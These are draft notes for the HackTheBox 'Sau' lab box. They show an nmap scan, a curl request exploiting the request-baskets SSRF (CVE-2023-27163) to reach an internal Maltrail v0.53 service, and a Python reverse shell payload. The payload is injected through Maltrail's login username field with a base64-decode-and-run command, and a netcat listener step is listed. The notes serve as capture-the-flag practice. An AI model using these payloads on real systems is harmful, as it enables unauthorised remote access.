#writeup-sau

# Sau (HackTheBox · Linux) - DRAFT ⚠️ stuck at foothold

> Raw notes. Status: got the SSRF + identified Maltrail RCE, stuck on executing the reverse shell.

## Box Info
| OS | Difficulty |
|----|------------|
| Linux | Easy |

## Enumeration
```bash
nmap -sC -sV 10.129.40.171 -v
```
```
22/tcp    open   ssh      OpenSSH 8.2p1 Ubuntu
80/tcp    filtered http
55555/tcp open    unknown  (request-baskets 1.2.1)
```
- Port 55555 runs **request-baskets v1.2.1**.
- Gobuster only found `/web`.

## SSRF (CVE-2023-27163)
request-baskets 1.2.1 is vulnerable to SSRF via the `forward_url` parameter on `/api/baskets/{name}`.
```bash
curl -X POST http://10.129.40.171:55555/api/baskets/ssrf \
  -H "Content-Type: application/json" -d '{
  "forward_url": "http://127.0.0.1:80",
  "proxy_response": true,
  "insecure_tls": false,
  "expand_path": true,
  "capacity": 250
}'

curl http://10.129.40.171:55555/ssrf
```
- Through the SSRF, port 80 reveals **Maltrail v0.53**.

## Next step - Maltrail RCE (where I'm stuck)
Maltrail <= v0.54 has unauthenticated OS command injection in the login process.

PoC (Exploit-DB, Maltrail v0.53 unauth RCE) builds a base64 python reverse shell and posts it to `/login` as the `username`:
```python
payload = 'python3 -c \'import socket,os,pty;s=socket.socket();s.connect(("<IP>",<PORT>));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn("/bin/sh")\''
# base64-encode, then:
# curl '<target>/login' --data 'username=;echo "<b64>" | base64 -d | sh'
```

### TODO
- [ ] Start `nc -lvnp <PORT>` listener ! 
- [ ] Run the PoC with my tun0 IP + port, targeting the basket collector URL (the SSRF basket that forwards to :80)
- [ ] Catch the shell, then start privesc enum

## Privesc
_(not reached yet)_

## References
- CVE-2023-27163 (request-baskets SSRF)
- Maltrail v0.53 unauthenticated RCE (Exploit-DB)
